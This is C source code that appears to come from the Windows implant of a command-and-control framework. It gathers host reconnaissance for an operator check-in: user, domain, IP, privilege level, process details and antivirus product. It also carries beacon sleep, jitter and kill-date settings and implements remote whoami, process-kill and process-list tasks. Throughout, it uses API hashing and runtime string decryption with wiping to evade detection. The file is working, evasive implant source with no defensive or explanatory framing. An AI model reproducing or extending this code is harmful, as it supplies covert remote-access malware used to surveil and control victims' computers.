#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

// Types for dynamic netapi32.dll calls (avoids lm.h dependency)
typedef unsigned long NET_API_STATUS;
typedef enum {
    NetSetupUnknownStatus = 0,
    NetSetupUnjoined,
    NetSetupWorkgroupName,
    NetSetupDomainName
} NETSETUP_JOIN_STATUS, *PNETSETUP_JOIN_STATUS;

// Get the integrity level of the current process
static uint32_t get_integrity_level(void) {
    HANDLE token;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return 2; // default Medium

    DWORD len = 0;
    GetTokenInformation(token, TokenIntegrityLevel, NULL, 0, &len);
    if (len == 0) { CloseHandle(token); return 2; }

    TOKEN_MANDATORY_LABEL *tml = (TOKEN_MANDATORY_LABEL *)malloc(len);
    if (!tml) { CloseHandle(token); return 2; }

    uint32_t level = 2;
    if (GetTokenInformation(token, TokenIntegrityLevel, tml, len, &len)) {
        DWORD rid = *GetSidSubAuthority(tml->Label.Sid,
                     (DWORD)(UCHAR)(*GetSidSubAuthorityCount(tml->Label.Sid) - 1));
        if (rid >= SECURITY_MANDATORY_SYSTEM_RID) level = 4;
        else if (rid >= SECURITY_MANDATORY_HIGH_RID) level = 3;
        else if (rid >= SECURITY_MANDATORY_MEDIUM_RID) level = 2;
        else if (rid >= SECURITY_MANDATORY_LOW_RID) level = 1;
        else level = 0;
    }

    free(tml);
    CloseHandle(token);
    return level;
}

// Check if running elevated (admin)
bool is_elevated(void) {
    BOOL elevated = FALSE;
    HANDLE token;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elev;
        DWORD size;
        if (GetTokenInformation(token, TokenElevation, &elev, sizeof(elev), &size))
            elevated = elev.TokenIsElevated;
        CloseHandle(token);
    }
    return elevated ? true : false;
}

// Get internal IP address
static void get_internal_ip(char *ip, size_t ip_len) {
    strncpy(ip, "0.0.0.0", ip_len);

    ULONG buf_len = 0;
    if (GetAdaptersInfo(NULL, &buf_len) != ERROR_BUFFER_OVERFLOW) return;

    IP_ADAPTER_INFO *adapters = (IP_ADAPTER_INFO *)malloc(buf_len);
    if (!adapters) return;

    if (GetAdaptersInfo(adapters, &buf_len) == NO_ERROR) {
        for (IP_ADAPTER_INFO *a = adapters; a; a = a->Next) {
            const char *addr = a->IpAddressList.IpAddress.String;
            if (strcmp(addr, "0.0.0.0") != 0 && strcmp(addr, "127.0.0.1") != 0) {
                strncpy(ip, addr, ip_len);
                break;
            }
        }
    }
    free(adapters);
}

// Get OS version string
static void get_os_version(char *version, size_t len) {
    typedef NTSTATUS (NTAPI *RtlGetVersionFn)(PRTL_OSVERSIONINFOW);
    RTL_OSVERSIONINFOW vi;
    vi.dwOSVersionInfoSize = sizeof(vi);

    {
        RtlGetVersionFn fn = RESOLVE_API(HASH_NTDLL, HASH_RtlGetVersion, RtlGetVersionFn);
        if (fn && fn(&vi) == 0) {
            snprintf(version, len, "Windows %lu.%lu Build %lu",
                     vi.dwMajorVersion, vi.dwMinorVersion, vi.dwBuildNumber);
            return;
        }
    }
    strncpy(version, "Windows (unknown)", len);
}

int recon_gather_checkin(checkin_t *ci, const char *agent_id,
                         uint32_t sleep_interval, uint32_t jitter_percent,
                         int64_t kill_date) {
    memset(ci, 0, sizeof(*ci));
    strncpy(ci->agent_id, agent_id, 36);

    // Hostname
    DWORD size = sizeof(ci->hostname);
    GetComputerNameA(ci->hostname, &size);

    // Username
    size = sizeof(ci->username);
    GetUserNameA(ci->username, &size);

    // Domain
    NETSETUP_JOIN_STATUS join_status;
    typedef NET_API_STATUS (WINAPI *NetGetJoinInformationFn)(LPCWSTR, LPWSTR*, PNETSETUP_JOIN_STATUS);
    char netapi_buf[32];
    obf_decrypt_to(OBF_NETAPI32, netapi_buf, sizeof(netapi_buf));
    HMODULE netapi = LoadLibraryA(netapi_buf);
    obf_wipe(netapi_buf, sizeof(netapi_buf));
    if (netapi) {
        NetGetJoinInformationFn fn = (NetGetJoinInformationFn)GetProcAddress(netapi, "NetGetJoinInformation");
        if (fn) {
            LPWSTR domain_name = NULL;
            if (fn(NULL, &domain_name, &join_status) == 0 && domain_name) {
                WideCharToMultiByte(CP_UTF8, 0, domain_name, -1, ci->domain, 256, NULL, NULL);
                // NetApiBufferFree
                typedef NET_API_STATUS (WINAPI *NetApiBufferFreeFn)(LPVOID);
                NetApiBufferFreeFn free_fn = (NetApiBufferFreeFn)GetProcAddress(netapi, "NetApiBufferFree");
                if (free_fn) free_fn(domain_name);
            }
        }
        FreeLibrary(netapi);
    }

    // Internal IP
    get_internal_ip(ci->internal_ip, sizeof(ci->internal_ip));

    // PID / PPID
    ci->pid = GetCurrentProcessId();
    // Get PPID via NtQueryInformationProcess or snapshot
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(pe);
        if (Process32First(snap, &pe)) {
            do {
                if (pe.th32ProcessID == ci->pid) {
                    ci->ppid = pe.th32ParentProcessID;
                    break;
                }
            } while (Process32Next(snap, &pe));
        }
        CloseHandle(snap);
    }

    // OS version
    get_os_version(ci->os_version, sizeof(ci->os_version));

    // Architecture
    SYSTEM_INFO sysinfo;
    GetNativeSystemInfo(&sysinfo);
    if (sysinfo.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64)
        strncpy(ci->arch, "x64", 7);
    else if (sysinfo.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL)
        strncpy(ci->arch, "x86", 7);
    else if (sysinfo.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_ARM64)
        strncpy(ci->arch, "arm64", 7);
    else {
        strncpy(ci->arch, "unknown", sizeof(ci->arch) - 1);
        ci->arch[sizeof(ci->arch) - 1] = '\0';
    }

    // Process name
    GetModuleFileNameA(NULL, ci->process_name, sizeof(ci->process_name));
    // Extract just the filename
    char *last_slash = strrchr(ci->process_name, '\\');
    if (last_slash) {
        memmove(ci->process_name, last_slash + 1,
                strlen(last_slash + 1) + 1);
    }

    ci->elevated = is_elevated();
    ci->integrity_level = get_integrity_level();
    ci->sleep_interval = sleep_interval;
    ci->jitter_percent = jitter_percent;
    ci->kill_date = kill_date;

    // AV product
    get_av_product(ci->av_product, sizeof(ci->av_product));

    return 0;
}

int cmd_whoami(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    char username[256] = {0};
    char hostname[256] = {0};
    DWORD usize = sizeof(username), hsize = sizeof(hostname);

    GetUserNameA(username, &usize);
    GetComputerNameA(hostname, &hsize);

    uint32_t integrity = get_integrity_level();
    bool elevated = is_elevated();
    const char *integrity_str;
    switch (integrity) {
        case 0: integrity_str = "Untrusted"; break;
        case 1: integrity_str = "Low"; break;
        case 2: integrity_str = "Medium"; break;
        case 3: integrity_str = "High"; break;
        case 4: integrity_str = "System"; break;
        default: integrity_str = "Unknown"; break;
    }

    char *output = (char *)malloc(1024);
    if (!output) return -1;

    snprintf(output, 1024,
             "%s\\%s\nIntegrity: %s\nElevated: %s",
             hostname, username, integrity_str,
             elevated ? "Yes" : "No");

    result->success = true;
    result->output = output;
    return 0;
}

int cmd_kill(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 1 || !task->args[0]) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("No PID specified");
        return -1;
    }

    DWORD pid = (DWORD)strtoul(task->args[0], NULL, 10);
    if (pid == 0) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("Invalid PID");
        return -1;
    }

    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!hProcess) {
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to open process");
        return -1;
    }

    if (!TerminateProcess(hProcess, 1)) {
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to terminate process");
        CloseHandle(hProcess);
        return -1;
    }

    CloseHandle(hProcess);

    char *output = (char *)malloc(128);
    if (output) {
        snprintf(output, 128, "Process %lu terminated successfully", (unsigned long)pid);
    }

    result->success = true;
    result->output = output;
    return 0;
}

int cmd_ps(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to create snapshot");
        return -1;
    }

    size_t cap = 8192;
    size_t len = 0;
    char *output = (char *)malloc(cap);
    if (!output) { CloseHandle(snap); return -1; }

    len += snprintf(output + len, cap - len, "%-8s %-8s %-4s %s\n",
                    "PID", "PPID", "THR", "NAME");
    len += snprintf(output + len, cap - len,
                    "-------- -------- ---- ----\n");

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            if (len + 512 >= cap) {
                cap *= 2;
                char *new_out = (char *)realloc(output, cap);
                if (!new_out) break;
                output = new_out;
            }
            len += snprintf(output + len, cap - len, "%-8lu %-8lu %-4lu %s\n",
                            pe.th32ProcessID, pe.th32ParentProcessID,
                            pe.cntThreads, pe.szExeFile);
        } while (Process32Next(snap, &pe));
    }

    CloseHandle(snap);
    output[len] = '\0';

    result->success = true;
    result->output = output;
    return 0;
}
